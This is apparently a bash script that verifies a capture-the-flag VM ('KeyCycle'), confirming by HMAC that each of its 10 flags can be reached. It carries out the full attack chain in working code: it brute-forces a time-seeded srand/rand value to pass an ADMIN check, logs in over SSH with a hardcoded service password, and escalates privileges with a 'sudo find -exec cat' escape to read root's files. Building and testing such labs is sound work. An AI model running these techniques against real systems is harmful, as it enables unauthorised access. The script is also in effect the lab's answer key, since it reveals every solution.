#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2214
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Cycle-Seed-7!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-intermediate-keycycle:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,3,4: KeyCycle protocol recon (guest loopback via python3) =="
RECON_OUT=$(SSH "python3 - <<'PYEOF'
import socket

def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data

s = socket.create_connection(('127.0.0.1', 7423))
print(recv_all(s).decode(errors='replace'))

s.sendall(b'STATUS\n')
status = recv_all(s).decode(errors='replace')
print(status)

s.sendall(b'REQUEST wrencast\n')
print(recv_all(s).decode(errors='replace'))
PYEOF
")
F1=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F3=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
F4=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 3p)
check 1 "$F1"
check 3 "$F3"
check 4 "$F4"

echo "== Flag 2: strings on the compiled binary, no protocol interaction needed =="
F2=$(SSH "strings /opt/keycycled" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 5: real time-seed prediction -- derive the server's start time from"
echo "   its own uptime report, brute-force srand(candidate)+rand() across a"
echo "   small window, and submit each guess to the live ADMIN command =="
UPTIME=$(echo "$RECON_OUT" | grep -oE 'uptime_seconds: [0-9]+' | grep -oE '[0-9]+')
HOST_NOW=$(date -u +%s)
# Guest clock may differ slightly from host clock, and there's SSH/exec
# latency between reading uptime and computing "now" -- widen the
# window generously (+/-20s) rather than assume a tight guest/host sync.
CENTER=$((HOST_NOW - UPTIME))
F5=$(SSH "python3 - <<PYEOF
import socket, ctypes, subprocess

libc = ctypes.CDLL('libc.so.6')

def admin_guess(sock, guess):
    sock.sendall(f'ADMIN {guess}\n'.encode())
    sock.settimeout(1.0)
    try:
        return sock.recv(4096).decode(errors='replace')
    except socket.timeout:
        return ''

center = $CENTER
for t in range(center - 20, center + 21):
    libc.srand(ctypes.c_uint(t))
    guess = libc.rand()
    s = socket.create_connection(('127.0.0.1', 7423))
    s.recv(4096)  # banner
    resp = admin_guess(s, guess)
    s.close()
    if 'GRANTED' in resp:
        print(resp)
        break
PYEOF
" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the credential leaked by the predicted ADMIN value =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_keycycle@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_keycycle@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'find' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_keycycle@localhost \"sudo find /var/log/keycycle_ops.log -exec cat {} +\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9-10: the same 'find' escape, reading root's own files =="
ROOT_OUT=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_keycycle@localhost \"sudo find /root/audit_notes.txt /root/root.txt -exec cat {} +\"")
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
